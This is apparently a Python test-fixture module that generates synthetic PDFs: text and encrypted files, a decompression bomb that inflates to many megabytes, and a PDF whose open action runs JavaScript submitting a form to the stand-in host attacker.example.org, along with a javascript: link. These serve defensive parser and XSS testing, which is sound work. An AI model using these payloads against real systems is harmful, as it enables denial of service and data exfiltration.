"""Synthetic PDFs for tests (no real documents)."""

import io
import zlib

from fpdf import FPDF
from pypdf import PdfWriter


def text_pdf(*pages: str) -> bytes:
    pdf = FPDF()
    pdf.set_font("Helvetica", size=12)
    for text in pages:
        pdf.add_page()
        if text:
            pdf.multi_cell(0, 8, text)
    return bytes(pdf.output())


def encrypted_pdf(user_password: str) -> bytes:
    writer = PdfWriter(clone_from=io.BytesIO(text_pdf("Secret synthetic content for tests.")))
    writer.encrypt(user_password=user_password, owner_password="owner-secret")
    out = io.BytesIO()
    writer.write(out)
    return out.getvalue()


def _deflate(chunk: bytes, repeat: int, prefix: bytes = b"", suffix: bytes = b"") -> bytes:
    """Compress ``prefix + chunk * repeat + suffix`` without building it in memory."""
    compressor = zlib.compressobj(9)
    parts = [compressor.compress(prefix)]
    parts += [compressor.compress(chunk) for _ in range(repeat)]
    parts += [compressor.compress(suffix), compressor.flush()]
    return b"".join(parts)


def decompression_bomb(expanded_mb: int) -> bytes:
    """One page whose text content stream inflates from a few KB to ``expanded_mb`` MB.

    The content is a single huge text-showing operation, so a parser has to hold it.
    """
    payload = _deflate(
        b"A" * 1024 * 1024, expanded_mb, prefix=b"BT /F1 12 Tf 72 720 Td (", suffix=b") Tj ET"
    )
    objects = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R"
        b" /Resources << /Font << /F1 << /Type /Font /Subtype /Type1 /BaseFont /Helvetica"
        b" >> >> >> >>",
        b"<< /Length %d /Filter /FlateDecode >>\nstream\n" % len(payload)
        + payload
        + b"\nendstream",
    ]
    out = io.BytesIO()
    out.write(b"%PDF-1.7\n")
    offsets = []
    for number, body in enumerate(objects, start=1):
        offsets.append(out.tell())
        out.write(b"%d 0 obj\n" % number + body + b"\nendobj\n")
    xref = out.tell()
    out.write(b"xref\n0 %d\n0000000000 65535 f \n" % (len(objects) + 1))
    for offset in offsets:
        out.write(b"%010d 00000 n \n" % offset)
    trailer = b"trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n"
    out.write(trailer % (len(objects) + 1, xref))
    return out.getvalue()


def javascript_pdf() -> bytes:
    """A synthetic PDF that tries to run JavaScript on open and via a link (XSS fixture)."""
    writer = PdfWriter(clone_from=io.BytesIO(text_pdf("Synthetic page with JavaScript inside.")))
    from pypdf.actions import JavaScript

    writer.add_open_action(
        JavaScript(
            "app.alert('pdf-js-executed'); this.submitForm('https://attacker.example.org/');"
        )
    )
    from pypdf.generic import (
        ArrayObject,
        DictionaryObject,
        FloatObject,
        NameObject,
        TextStringObject,
    )

    link = DictionaryObject(
        {
            NameObject("/Type"): NameObject("/Annot"),
            NameObject("/Subtype"): NameObject("/Link"),
            NameObject("/Rect"): ArrayObject([FloatObject(v) for v in (50, 50, 300, 100)]),
            NameObject("/A"): DictionaryObject(
                {
                    NameObject("/S"): NameObject("/URI"),
                    NameObject("/URI"): TextStringObject("javascript:alert('link-executed')"),
                }
            ),
        }
    )
    writer.add_annotation(page_number=0, annotation=link)
    out = io.BytesIO()
    writer.write(out)
    return out.getvalue()
